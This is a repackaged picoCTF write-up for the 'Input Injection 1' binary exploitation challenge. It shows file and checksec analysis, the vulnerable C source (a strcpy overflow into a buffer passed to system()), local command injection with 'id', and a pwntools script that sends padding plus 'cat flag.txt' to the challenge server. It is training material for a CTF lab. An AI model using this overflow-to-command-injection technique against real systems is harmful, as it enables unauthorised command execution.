# Input Injection 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9D9612CA1CB29264`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_1.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_1.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/525

## Concept

We start with some basic file analysis of the binary. We have a 64-bit ELF binary which isn't stripped. Let's execute it and learn more. Nothing too revealing. We need to check the source code.

## Objective

Reproduce the documented solution for Input Injection 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Basic file analysis
- Analyse the source code
- Local verification

## Tools

netcat, python, pwntools, checksec, strings, file, wireshark, docker

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/525

**Expected:** Level: Medium
Points: 100
Tags: Binary Exploitation, picoMini by CMU-Africa, browser_webshell_solvable
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: Yahaya Meddy

Description:
A friendly program wants to greet you… but its goodbye might say more than it should. 
Can you convince it to reveal the flag?

connect to the challenge instance nc amiable-citadel.picoctf.net 54705. 
You can Download the program file here. And source code

Hints:
1. Look closely at how the program stores and uses your input.

### analysis: Basic file analysis

We start with some basic file analysis of the binary. We have a 64-bit ELF binary which isn't stripped. Let's execute it and learn more. Nothing too revealing. We need to check the source code.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_1]
└─$ ./vuln
What is your name?
Cajac
Goodbye, Cajac!
Linux
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_1]
└─$ file vuln
vuln: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=2d121a457a25bd2e580c21b4fe8e048db9f1dcd9, for GNU/Linux 3.2.0, not stripped

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_1]
└─$ checksec --file=vuln
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   72 Symbols        No    0               3               vuln

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_1]
└─$ strings -n 6 vuln                       
/lib64/ld-linux-x86-64.so.2
libc.so.6
fflush
strcpy
printf
strcspn
stdout
system
__libc_start_main
GLIBC_2.2.5
__gmon_start__
[

### exploitation: Analyse the source code

Next, we analyse the source code. The main function: Asks for your name with printf Reads the name with fgets and stores it into the name buffer which is 200 bytes large. Null-terminates the name on any newlines. Calls the fun function with name and "uname" as arguments. The fun function: Copies the cmd parameter to the c buffer Copies the name parameter to the buffer buffer (in an unsafe way). The buffer is only 10 bytes large. Prints "Goodbye" with the buffer as input Calls system with c as an

```c
#include 
#include 
#include  

void fun(char *name, char *cmd);

int main() {
    char name[200];
    printf("What is your name?\n");
    fflush(stdout);

    fgets(name, sizeof(name), stdin);
    name[strcspn(name, "\n")] = 0;

    fun(name, "uname");
    return 0;
}

void fun(char *name, char *cmd) {
    char c[10];
    char buffer[10];

    strcpy(c, cmd);
    strcpy(buffer, name);

    printf("Goodbye, %s!\n", buffer);
    fflush(stdout);
    system(c);
}
```

### analysis: Local verification

Let's first verify the vulnerability locally with the id command. Success!

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_1]
└─$ ./vuln    
What is your name?
1234567890id
Goodbye, 1234567890id!
uid=1000(kali) gid=1000(kali) groups=1000(kali),4(adm),20(dialout),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),100(users),101(netdev),106(bluetooth),113(scanner),136(wireshark),137(kaboxer),139(docker)

### analysis: Write a Python script

Now we can write a small Python script with the help of pwntools. Install with sudo apt install python3-pwntools if needed.

```python
#!/usr/bin/python

from pwn import *

SERVER = 'amiable-citadel.picoctf.net'
PORT = 54705

OFFSET = 10
CMD = b'cat flag.txt'

exe = context.binary = ELF('./vuln', checksec=False)

# Set output level (critical, error, warning, info, debug)
context.log_level = "warning"

# Connect to server
io = remote(SERVER, PORT)  

# Create and send payload
payload = b'Q'*OFFSET + CMD
io.sendlineafter(b"What is your name?\n", payload)

# Read the output and get the flag
goodbye = io.recvline()
flag = io.recvallS()
print(flag)
io.close()
```

### flag_recovery: Get the flag

Finally, we execute the script to get the flag. For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_1]
└─$ ./solve.py
<REDACTED_FLAG>
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_1.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoMini_by_CMU-Africa/Binary_Exploitation/Input_Injection_1.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
